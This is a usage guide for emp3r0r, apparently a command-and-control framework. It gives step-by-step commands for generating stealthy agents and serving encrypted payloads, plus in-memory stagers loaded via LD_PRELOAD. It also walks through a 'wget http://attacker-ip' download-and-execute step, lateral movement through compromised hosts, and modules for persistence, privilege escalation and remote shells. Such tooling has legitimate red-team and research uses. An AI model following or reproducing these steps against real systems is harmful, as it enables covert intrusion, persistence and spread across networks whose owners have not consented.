# emp3r0r Workflow

This guide outlines the typical workflow for using emp3r0r, from setting up the C2 server to managing agents.

## 1. Start the C2 Server

The C2 server is the central hub for managing agents.

```bash
# Start the C2 server
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

Then, in a new terminal window (or tmux pane), start the client console:

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

This will launch the console interface.

## 2. Generate an Agent (with Conditional C2)

Generate the agent from the console and enable conditional C2 so it only calls home when your indicator is online. Use a non-zero `--indicator-wait-max` or the feature stays off.

```bash
# In the emp3r0r console (validate flags in generate cmd)
generate --type linux_executable --arch amd64 \
    --indicator https://example.com/ok.txt \
    --indicator-wait-min 60 --indicator-wait-max 180
```

Key flags (see `generate -h`):

- `--type`: Payload type (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`).
- `--arch`: Target architecture (`amd64`, `386`, `arm64`, ...).
- `--indicator`: URL agents must reach before contacting C2.
- `--indicator-wait-min` / `--indicator-wait-max`: Randomized delay between indicator checks. **`--indicator-wait-max` must be > 0** to enable conditional C2.
- `--cc`, `--proxy`, `--cdn`, `--kcp`: Transport options as needed.

The generated agent is saved under `~/.emp3r0r` (default workspace).

## 3. Set up a Listener

emp3r0r provides listeners to serve payloads over encrypted channels. There are two types of listeners:

### Listener Types

emp3r0r supports three listener protocols, all with AES encryption and optional compression:

1. **HTTP AES Compressed** (`http_aes_compressed`): HTTP-based listener with AES-128-CTR encryption and deflate compression. Recommended for most deployments due to HTTP protocol compatibility.
2. **TCP AES Compressed** (`tcp_aes_compressed`): Raw TCP listener with AES-128-CTR encryption and deflate compression. Faster than HTTP but less stealthy.
3. **UDP AES Compressed** (`udp_aes_compressed`): UDP-based listener with AES-128-CTR encryption and deflate compression. Useful for specific scenarios requiring connectionless protocol.

### Standalone Listener vs. Agent-Side Listener Module

#### Standalone Listener

The standalone listener is a separate binary that can be deployed on any system:

- **Use Case**: Initial payload delivery for first-stage access
- **Deployment**: Run on infrastructure separate from your C2 server for better OpSec
- **Security**: Keeps C2 infrastructure hidden; listener can be ephemeral
- **Installation**: Available as `emp3r0r-listener` if installed with `build.sh --install`

**Example Usage:**

```bash
# HTTP listener (recommended for initial access)
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type http

# TCP listener (faster, less stealthy)
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type tcp

# UDP listener
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type udp
```

Or compile manually:

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --port 8080 --key my_secret_key --type http
```

#### Agent-Side Listener Module

The listener module runs on compromised agents within the target network:

- **Use Case**: Lateral movement and internal payload distribution
- **Deployment**: Activated via console on already-compromised hosts
- **Advantage**: Bypasses slow C2 connections; delivers payloads at LAN speeds
- **Workflow**:
  1. Upload agent payload to compromised host
  2. Activate listener module on that host
  3. Build stagers pointing to the internal listener
  4. Deploy to additional internal targets

**Example Usage:**

From the emp3r0r console:

```bash
# Select the compromised agent
target <agent_id>

# Configure and run listener module
use listener
set payload /tmp/agent              # Path to agent binary on compromised host
set listener http_aes_compressed    # or tcp_aes_compressed, udp_aes_compressed
set port 8080
set compression on
set passphrase my_secret_key
run
```

## 4. Set up a Stager (recommended for stealth)

Use the stager to keep the full agent encrypted at rest and only decrypt in memory on the target.

1. **Host the encrypted payload**: From the console, run `use stager`, set `DOWNLOAD_HOST`, `DOWNLOAD_PORT`, `DOWNLOAD_PATH`, `DOWNLOAD_KEY`, choose `BUILD_EXE`/`ARCH`, then `run` to build the stager and place the encrypted payload on the emp3r0r listener (you can put a reverse proxy in front of it).
2. **Serve the payload**: Serve it via the emp3r0r listener (optionally behind a reverse proxy); the stager cannot download from arbitrary servers. The listener type must match the stager's configuration (HTTP, TCP, or UDP).
3. **Deploy stager to target**: Drop `stager.so` (preferred) or the executable to the target.
4. **Execute**: For `.so`, load via `LD_PRELOAD=./stager.so <benign_cmd>`; for exe, run it directly. The stager fetches, decrypts, and runs the agent in memory, then obeys the conditional C2 indicator before contacting C2.

## 5. Deploy to Target

Transfer the agent (or stager) to the target machine. You can use `scp`, `curl`, `wget`, or any other method.

### Execution

- **Stager path (recommended)**

```bash
# On target
wget http://attacker-ip:8000/stager.so
LD_PRELOAD=./stager.so ls   # or run stager executable directly
```

The stager pulls the encrypted agent, decrypts in memory, and the agent waits on your indicator before dialing C2.

- **Standalone agent**

```bash
chmod +x agent
./agent
```

### Lateral Movement with Agent-Side Listener

For internal network propagation:

1. Set up an agent-side listener on a compromised host (see **Agent-Side Listener Module** above)
2. Build stagers that point to the internal listener IP:

```bash
# From emp3r0r console
use stager
set DOWNLOAD_HOST <compromised-host-ip>
set DOWNLOAD_PORT 8080
set DOWNLOAD_PATH /
set DOWNLOAD_KEY my_secret_key
# Match the listener type configured on the agent
set LISTENER_TYPE http  # or tcp, udp
run
```

3. Deploy the stager to additional internal targets, which will download from the compromised host

## 6. Manage Agents

Once the agent runs, it will connect back to the C2 server. You will see a notification in the console.

```bash
# List connected agents
ls_targets

# Select an agent to interact with
target <agent_id>
# or
target <agent_tag>
```

## 7. Post-Exploitation

After selecting an agent, you can use various modules to perform tasks.

```bash
# List available modules
ls_modules

# Use a module
use <module_name>

# Set module options
set <option> <value>

# Run the module
run
```

### Common Tasks

- **File Management**: Use `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` commands directly in the console.
- **Shell Access**: Use the `interactive_shell` module for a fully interactive shell.
- **Persistence**: Use the `get_persistence` module.
- **Privilege Escalation**: Use the `lpe_suggest` module.
- **Lateral Movement**: Use the `listener` module to serve payloads internally (see section 3).
